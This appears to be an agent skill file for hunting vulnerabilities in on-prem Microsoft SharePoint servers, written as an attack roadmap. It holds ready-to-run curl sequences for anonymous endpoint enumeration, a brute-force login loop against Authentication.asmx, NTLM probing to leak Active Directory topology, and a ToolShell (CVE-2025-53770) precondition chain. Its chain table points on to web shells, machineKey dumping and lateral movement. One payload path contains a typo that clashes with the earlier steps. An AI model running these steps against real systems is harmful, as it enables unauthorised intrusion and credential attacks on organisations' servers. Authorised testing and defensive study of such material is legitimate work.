---
name: hunt-sharepoint
description: "Hunt Microsoft SharePoint Server (2013/2016/2019/Subscription Edition) on-prem farms — anonymous endpoint enumeration, version disclosure, legacy SOAP login bypass (Authentication.asmx), ToolShell precondition chain (CVE-2025-53770), SafeControl reflection enumeration via Picker.aspx, NTLM Type-2 AD topology disclosure, custom-branding module discovery, EoL farm permanent-CVE-window exploitation, FormDigest anonymous issuance, file-extension blocklist NOT-an-oracle pattern, custom-zone Forms auth bridging on-prem AD. Use when target has SharePoint headers (SPRequestGuid, X-MS-InvokeApp, X-SharePointHealthScore, MicrosoftSharePointTeamServices) or paths (/_layouts/15/, /_vti_bin/, /_api/, /_catalogs/)."
sources: github, authorized-engagement
report_count: 1
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "SharePoint headers: SPRequestGuid, X-MS-InvokeApp, X-SharePointHealthScore, MicrosoftSharePointTeamServices"
  - "URL fingerprints: /_layouts/15/, /_vti_bin/, /_api/, /_catalogs/"
  - "Body signals: <meta name=\"GENERATOR\" content=\"Microsoft SharePoint\" />, __REQUESTDIGEST, __VIEWSTATEENCRYPTED="""
  - "Tech-stack: Microsoft-IIS/10.0, AWS ELB fronting IIS, WWW-Authenticate: NTLM"
requires:
  - "Target serves SharePoint Server (2013/2016/2019/SE) on-prem or hosted infrastructure"
  - "Anonymous access to at least one SharePoint endpoint"
skip_if:
  - "Target responds with 403/404 to all SharePoint fingerprints"
  - "SharePoint Online (SP Online) or modern SPO with no on-prem farm"
related_skills:
  hunt-auth-bypass: "Legacy SOAP Authentication.asmx bypass is WordPress XMLRPC equivalent"
  hunt-ntlm-info: "NTLM Type-2 challenge decodes AD topology"
  hunt-aspnet: "ViewState dual-parser and machineKey patterns apply"
  hunt-rce: "ToolShell precondition chain maps to CVE-2025-53770"

## GRAPH

### 1. DETECT_SHAREPOINT
type: probe
action: "Identify SharePoint presence via headers and version fingerprints"
run: |
  curl -sk "https://$TARGET/_vti_inf.html"
  curl -sk "https://$TARGET/_api/contextinfo" -X POST -H "Accept: application/json;odata=verbose"
pass: "SPRequestGuid header present AND version detected (15.x or 16.x)" → 2. ENUMERATE_ENDPOINTS
fail: "No SharePoint headers/signatures" → 5. NOT_VULNERABLE
note: "Multiple fingerprint matches increase confidence"

### 2. ENUMERATE_ENDPOINTS
 type: probe
action: "Anonymous endpoint matrix walk for version and exploitable surfaces"
run: |
  # Version endpoints
  curl -sk "https://$TARGET/_layouts/15/start.aspx"
  curl -sk "https://$TARGET/_api/contextinfo" -X POST -H "Accept: application/json;odata=verbose"
  # ToolShell precondition
  curl -sk "https://$TARGET/_layouts/15/ToolPane.aspx?DisplayMode=Edit"
  # Legacy SOAP
  curl -sk -X POST "https://$TARGET/_vti_bin/Authentication.asmx" -H "Content-Type: text/xml" -H "SOAPAction: http://schemas.microsoft.com/sharepoint/soap/Mode" -d '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><Mode xmlns="http://schemas.microsoft.com/sharepoint/soap/" /></soap:Body></soap:Envelope>'
  # NTLM challenge
  curl -sk -I -H "Authorization: NTLM TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==" "https://$TARGET/_vti_bin/Authentication.asmx"
pass: "Anonymous access confirmed to version endpoints AND ToolShell preconditions present (GET returns __REQUESTDIGEST AND __VIEWSTATEENCRYPTED=\"\")" → 3. CHECK_AUTH_BYPASS
fail: "Authentication required on all endpoints" → 5. NOT_VULNERABLE
note: "Any anonymous endpoint success contributes to attack surface"

### 3. CHECK_AUTH_BYPASS
 type: detect
action: "Test legacy SOAP Authentication.asmx for anonymous credential validation"
run: |
  # Mode check
  curl -sk -X POST "https://$TARGET/_vti_bin/Authentication.asmx" -H "Content-Type: text/xml; charset=utf-8" -H "SOAPAction: http://schemas.microsoft.com/sharepoint/soap/Mode" -d '<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><Mode xmlns="http://schemas.microsoft.com/sharepoint/soap/" /></soap:Body></soap:Envelope>'
  # Brute-force test (10 non-existent users with distinct passwords)
  for i in {1..10}; do
    curl -sk -X POST "https://$TARGET/_vti_bin/Authentication.asmx" -H "Content-Type: text/xml; charset=utf-8" -H "SOAPAction: http://schemas.microsoft.com/sharepoint/soap/Login" -d "<?xml version=\"1.0\" encoding=\"utf-8\"?><soap:Envelope xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\"><soap:Body><Login xmlns=\"http://schemas.microsoft.com/sharepoint/soap/\"><username>test-user-$i</username><password>wrong-$i</password></Login></soap:Body></soap:Envelope>"
  done
pass: "Mode=Forms returned AND 10 uniform timing responses (~0.6-0.9s) with no rate limiting" → 4. CHECK_TOOLSHELL_PRECONDITION
fail: "Mode=Windows OR rate limiting detected" → 5. NOT_VULNERABLE
note: "Uniform timing proves no lockout/brute-force protection"

### 4. CHECK_TOOLSHELL_PRECONDITION
 type: probe
action: "Validate CVE-2025-53770 ToolShell precondition chain"
run: |
  # Step a: GET ToolPane.aspx for digest and ViewState
  curl -sk "https://$TARGET/_layouts/15/ToolPane.aspx?DisplayMode=Edit"
  # Step b: POST _api/contextinfo for FormDigest
  FORM_DIGEST=$(curl -sk -X POST "https://$TARGET/_api/contextinfo" -H "Accept: application/json;odata=verbose" | jq -r '.d.GetContextWebInformation.FormDigestValue')
  # Step c: POST ToolPane.aspx with digest
  curl -sk -X POST "https://$TARGET/_layouts/15/ToolPane.aspx?DisplayMode=Edit" -H "X-RequestDigest: $FORM_DIGEST" -d "MSOSPWebPartManager_DisplayModeName=Browse&MSOTlPn_Button=none"
pass: "GET returns __REQUESTDIGEST AND __VIEWSTATEENCRYPTED=\"\" AND FormDigest valid AND POST returns 200" → 6. WRITE_FINDING
fail: "Missing preconditions (encrypted ViewState or missing digest)" → 7. NOT_VULNERABLE
note: "EoL SP2013 automatically critical; encrypted ViewState on newer versions still exploitable via machineKey dump"

### 5. NOT_VULNERABLE
 type: report
severity: none
action: "No exploitable SharePoint surface detected"

### 6. WRITE_FINDING
 type: report
severity: Critical
title: "SharePoint RCE via ToolShell Precondition (CVE-2025-53770) and Auth Bypass"
evidence:
  - "Anonymous ToolPane.aspx access with __REQUESTDIGEST and unencrypted ViewState"
  - "FormDigest issuance from _api/contextinfo POST"
  - "Authentication.asmx anonymous Mode=Forms and no rate limiting"
  - "Version disclosure from _vti_inf.html or _api/contextinfo"
note: "Critical for EoL SP2013 (no patch); High for patched versions with exploitable chain"

## PAYLOADS

### AUTHENTICATION.ASMX SOAP LOGIN
```xml
<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><Login xmlns="http://schemas.microsoft.com/sharepoint/soap/"><username>USERNAME</username><password>PASSWORD</password></Login></soap:Body></soap:Envelope>
```
### TOOLSHELL PRECONDITION CHAIN
```bash
curl -sk "https://$TARGET/_layouts/15/ToolPane.aspx?DisplayMode=Edit"
curl -sk -X POST "https://$TARGET/_api/contextinfo" -H "Accept: application/json;odata=verbose"
curl -sk -X POST "https://$TARGET/__layouts/15/ToolPane.aspx?DisplayMode=Edit" -H "X-RequestDigest: <digest>" -d "MSOSPWebPartManager_DisplayModeName=Browse&MSOTlPn_Button=none"
```
### NTLM TYPE-2 DECODING
```python
import base64, struct
ntlm_challenge = base64.b64decode('TlRMTVNTUAADAAAAGAgAD...')
# Decode Type-2 to extract NetBIOS domain, DNS forest, computer name
```

## VALIDATION

Before reporting, confirm ALL three:
1. Anonymous access to ToolPane.aspx returns __REQUESTDIGEST AND __VIEWSTATEENCRYPTED="" in the same response
2. Authentication.asmx returns Mode=Forms AND accepts 10 synthetic login attempts with uniform timing (~0.6-0.9s each)
3. FormDigest from _api/contextinfo POST is valid (1800s window) and accepted as X-RequestDigest header on ToolPane.aspx POST

False positives:
- SP Online or modern SharePoint with no on-prem farm
- SharePoint endpoints behind authentication (403/404 responses)
- ViewState encrypted (non-empty) requires machineKey recovery first (still exploitable but different chain)

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| SharePoint Auth Bypass | hunt-auth-bypass | Brute-force credentials → lateral movement in AD |
| SharePoint NTLM Leak | hunt-ntlm-info | AD topology discovery → targeted attacks |
| ToolShell RCE | hunt-rce | Web shell → dump machineKey → persistent RCE |
| EoL SP2013 | hunt-sharepoint-eol | Every post-April-2023 CVE permanently unpatched |
| Custom Branding | hunt-custom-branding | XSS/XXE in branded modules via discovered paths |

## REFERENCES
- CVE-2025-53770 / 53771 ToolShell vulnerability details
- CVE-2025-49706 auth bypass via crafted Referer
- CVE-2025-49704 deserialization in ToolPane.aspx
- SharePoint 2013 EoL April 2023 announcement
- Microsoft SharePoint Team Services header patterns
- SPRequestGuid header fingerprinting methodology
- Authentication.asmx legacy SOAP documentation
- NTLM Type-2 challenge decoding guides
- Picker.aspx SafeControl enumeration patterns
- Download.aspx internal path resolver analysis
- Custom-branding module discovery techniques

---